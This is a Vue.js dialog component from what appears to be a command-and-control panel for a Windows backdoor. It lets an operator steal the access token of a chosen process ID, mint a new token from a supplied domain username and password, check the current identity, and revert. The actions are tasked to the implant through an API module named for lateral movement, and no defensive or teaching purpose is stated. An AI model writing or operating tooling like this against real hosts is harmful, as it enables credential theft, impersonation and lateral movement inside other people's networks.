<template>
  <el-dialog v-model="visible" title="令牌操纵" width="560px" append-to-body>
    <div v-if="!canToken">
      <el-alert
        type="warning"
        :closable="false"
        show-icon
        title="仅支持在线 Windows 主机且后门上报 token_ops_v1（重新编译并部署带令牌能力的后门）"
      />
    </div>
    <template v-else>
      <el-alert
        type="info"
        :closable="false"
        show-icon
        style="margin-bottom: 10px"
        title="模拟令牌只存在于后门进程内存：steal/make 替换当前模拟，revert 恢复；横向投递的「当前模拟令牌」形态使用它。"
      />
      <el-form :model="form" label-width="92px" size="small">
        <el-form-item label="窃取令牌">
          <div style="display: flex; gap: 8px; width: 100%">
            <el-input-number v-model="form.pid" :min="0" :max="4194304" controls-position="right" placeholder="PID" style="width: 160px" />
            <el-button size="small" type="primary" plain @click="steal">steal</el-button>
          </div>
        </el-form-item>
        <el-divider style="margin: 8px 0" />
        <el-form-item label="铸造令牌">
          <el-input v-model="form.username" placeholder="DOMAIN\\user 或 user@domain" style="margin-bottom: 6px" />
          <el-input v-model="form.password" type="password" show-password placeholder="口令（即用即弃，日志掩码）" style="margin-bottom: 6px" />
          <div style="display: flex; gap: 8px">
            <el-select v-model="form.logon_type" style="width: 160px">
              <el-option label="netonly（仅网络凭据）" value="netonly" />
              <el-option label="interactive" value="interactive" />
            </el-select>
            <el-button size="small" type="primary" plain @click="make">make</el-button>
          </div>
        </el-form-item>
        <el-divider style="margin: 8px 0" />
        <el-form-item label="当前身份">
          <div style="display: flex; gap: 8px">
            <el-button size="small" plain @click="status">查询</el-button>
            <el-button size="small" type="warning" plain @click="revert">恢复进程身份</el-button>
          </div>
        </el-form-item>
      </el-form>
    </template>
    <template #footer><el-button @click="visible = false">关闭</el-button></template>
  </el-dialog>
</template>

<script>
import { tokenTask } from '@/api/lateral'

export default {
  name: 'TokenDialog',
  props: {
    host: { type: Object, default: () => ({}) }
  },
  data() {
    return {
      visible: false,
      form: {
        pid: 0,
        username: '',
        password: '',
        logon_type: 'netonly'
      }
    }
  },
  computed: {
    isWindows() {
      return String(this.host.osType || '').toLowerCase().indexOf('win') >= 0
    },
    canToken() {
      const caps = String(this.host.caps || '').split(',').map((s) => s.trim())
      return !!this.host.online && this.isWindows && caps.indexOf('token_ops_v1') >= 0
    }
  },
  methods: {
    open() {
      this.visible = true
      this.form = { pid: 0, username: '', password: '', logon_type: 'netonly' }
    },
    async call(action, payload) {
      const res = await tokenTask(action, { id: this.host.id, ...payload })
      this.$message({ message: (res && res.message) || '任务已下发，结果见任务日志', type: 'success' })
      this.$emit('action')
    },
    steal() {
      if (!this.form.pid) {
        this.$message({ message: '请填写 PID', type: 'warning' })
        return
      }
      this.call('steal', { pid: this.form.pid })
    },
    make() {
      if (!this.form.username || !this.form.password) {
        this.$message({ message: '请填写用户名与口令', type: 'warning' })
        return
      }
      this.call('make', {
        username: this.form.username,
        password: this.form.password,
        logon_type: this.form.logon_type
      })
      this.form.password = ''
    },
    revert() {
      this.call('revert', {})
    },
    status() {
      this.call('status', {})
    }
  }
}
</script>
